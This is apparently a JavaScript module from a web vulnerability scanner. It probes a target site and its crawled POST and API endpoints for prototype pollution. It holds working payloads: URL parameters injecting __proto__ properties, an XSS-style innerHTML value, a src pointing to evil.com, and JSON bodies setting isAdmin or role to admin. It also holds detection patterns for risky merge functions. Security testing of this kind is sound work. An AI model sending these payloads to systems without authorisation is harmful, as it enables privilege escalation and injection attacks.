const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanPrototypePollution(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);

    // URL-based prototype pollution payloads
    const urlPayloads = [
        { p: '__proto__[polluted]=bughunterprobe', n: 'URL __proto__' },
        { p: '__proto__.polluted=bughunterprobe', n: 'URL __proto__ dot' },
        { p: 'constructor[prototype][polluted]=bughunterprobe', n: 'URL constructor.prototype' },
        { p: 'constructor.prototype.polluted=bughunterprobe', n: 'URL constructor dot' },
        { p: '__proto__[innerHTML]=<img/src=x>', n: 'URL __proto__ XSS' },
        { p: '__proto__[src]=//evil.com', n: 'URL __proto__ src' },
    ];

    // Test URL-based pollution
    for (const { p, n } of urlPayloads) {
        try {
            const testUrl = `${targetUrl}${targetUrl.includes('?') ? '&' : '?'}${p}`;
            const res = await fetchPage(testUrl, { timeout: 8000 });
            results._requestLog.push(logRequest('GET', testUrl, res.status, res._elapsed, `pp:${n}`));
            const body = typeof res.data === 'string' ? res.data : '';

            // Check if pollution marker appears in response (NOT just echoed as param value)
            if (body.includes('bughunterprobe')) {
                // Check if the probe appears outside of the URL parameter context
                // Strip the query string reflection and check if probe still appears
                const bodyWithoutQuery = body.replace(/bughunterprobe/g, '');
                const originalWithoutQuery = body.replace(new RegExp(encodeURIComponent('bughunterprobe'), 'g'), '');
                if (bodyWithoutQuery.length < body.length - p.length) {
                    // Probe appears more times than just the parameter echo
                    results.push(makeResult('prototypePollution', `Prototype Pollution: ${n}`, 'high',
                        'Prototype pollution marker reflected in response beyond parameter echo — client or server-side pollution possible.',
                        { payload: p }));
                }
            }
        } catch { }
    }

    // JSON-based prototype pollution for POST endpoints
    const jsonPayloads = [
        { data: { '__proto__': { 'polluted': 'bughunterprobe' } }, n: 'JSON __proto__' },
        { data: { 'constructor': { 'prototype': { 'polluted': 'bughunterprobe' } } }, n: 'JSON constructor.prototype' },
        { data: { '__proto__': { 'isAdmin': true } }, n: 'JSON __proto__ isAdmin' },
        { data: { '__proto__': { 'role': 'admin' } }, n: 'JSON __proto__ role' },
        { data: { '__proto__': { 'admin': true } }, n: 'JSON __proto__ admin' },
        { data: { '__proto__': { 'status': 200 } }, n: 'JSON __proto__ status' },
    ];

    const endpoints = [targetUrl];
    if (crawlData && crawlData.forms) {
        crawlData.forms.filter(f => f.method === 'POST').slice(0, 5).forEach(f => endpoints.push(f.action));
    }
    if (crawlData && crawlData.endpoints) {
        crawlData.endpoints.filter(e => e.type === 'api').slice(0, 5).forEach(e => endpoints.push(e.url));
    }

    const tested = new Set();
    for (const ep of endpoints) {
        if (tested.has(ep)) continue;
        tested.add(ep);

        for (const { data, n } of jsonPayloads) {
            try {
                const res = await fetchPage(ep, {
                    method: 'POST',
                    data,
                    headers: { 'Content-Type': 'application/json' },
                    timeout: 8000
                });
                results._requestLog.push(logRequest('POST', ep, res.status, res._elapsed, `pp-json:${n}`));
                const body = typeof res.data === 'string' ? res.data : JSON.stringify(res.data || '');

                // Check for indicators that pollution worked
                if (body.includes('polluted') || body.includes('bughunterprobe')) {
                    results.push(makeResult('prototypePollution', `Server PP: ${n}`, 'critical',
                        `Prototype pollution via JSON body at ${ep}. Server-side Object.assign or similar is vulnerable.`,
                        { endpoint: ep, payload: n }));
                }

                // Check for privilege escalation indicators
                if (/admin.*true|role.*admin|isAdmin.*true/i.test(body)) {
                    results.push(makeResult('prototypePollution', `Privilege escalation via PP`, 'critical',
                        `Prototype pollution may have escalated privileges at ${ep}.`,
                        { endpoint: ep, payload: n }));
                }

                // Check for server errors (indicates the server processes __proto__)
                if (res.status === 500) {
                    results.push(makeResult('prototypePollution', `Server error on PP: ${ep}`, 'medium',
                        'Server returned 500 with prototype pollution payload — may be processing __proto__.',
                        { endpoint: ep, payload: n, status: res.status }));
                }
            } catch { }
        }
    }

    // Client-side: Check for vulnerable JS libraries
    try {
        const res = await fetchPage(targetUrl);
        const body = typeof res.data === 'string' ? res.data : '';

        // Check for known vulnerable patterns in client JS
        const vulnerablePatterns = [
            { pattern: /Object\.assign\s*\(/, n: 'Object.assign usage', risk: 'Potential prototype pollution sink' },
            { pattern: /\.extend\s*\(/, n: 'jQuery.extend / _.extend', risk: 'Deep extend may allow pollution' },
            { pattern: /merge\s*\(/, n: 'Deep merge function', risk: 'Custom merge may allow pollution' },
            { pattern: /lodash|underscore/i, n: 'Lodash/Underscore detected', risk: 'Older versions vulnerable to CVE-2019-10744' },
            { pattern: /defaultsDeep/, n: 'lodash.defaultsDeep', risk: 'Known prototype pollution vector' },
        ];

        for (const { pattern, n, risk } of vulnerablePatterns) {
            if (pattern.test(body)) {
                results.push(makeResult('prototypePollution', `Client-side: ${n}`, 'low',
                    risk, { pattern: n }));
            }
        }

        // Check linked JS files for vulnerable functions
        if (crawlData && crawlData.jsFiles) {
            for (const jsUrl of crawlData.jsFiles.slice(0, 10)) {
                try {
                    const jsRes = await fetchPage(jsUrl, { timeout: 5000 });
                    const jsBody = typeof jsRes.data === 'string' ? jsRes.data : '';
                    for (const { pattern, n, risk } of vulnerablePatterns) {
                        if (pattern.test(jsBody)) {
                            results.push(makeResult('prototypePollution', `JS file: ${n}`, 'low',
                                `${risk} in ${new URL(jsUrl).pathname}`,
                                { file: jsUrl, pattern: n }));
                            break;
                        }
                    }
                } catch { }
            }
        }
    } catch { }

    if (results.filter(r => r.severity !== 'info' && r.severity !== 'low').length === 0) {
        results.push(makeResult('prototypePollution', 'No prototype pollution found', 'info', ''));
    }
    return results;
}

module.exports = { scanPrototypePollution };
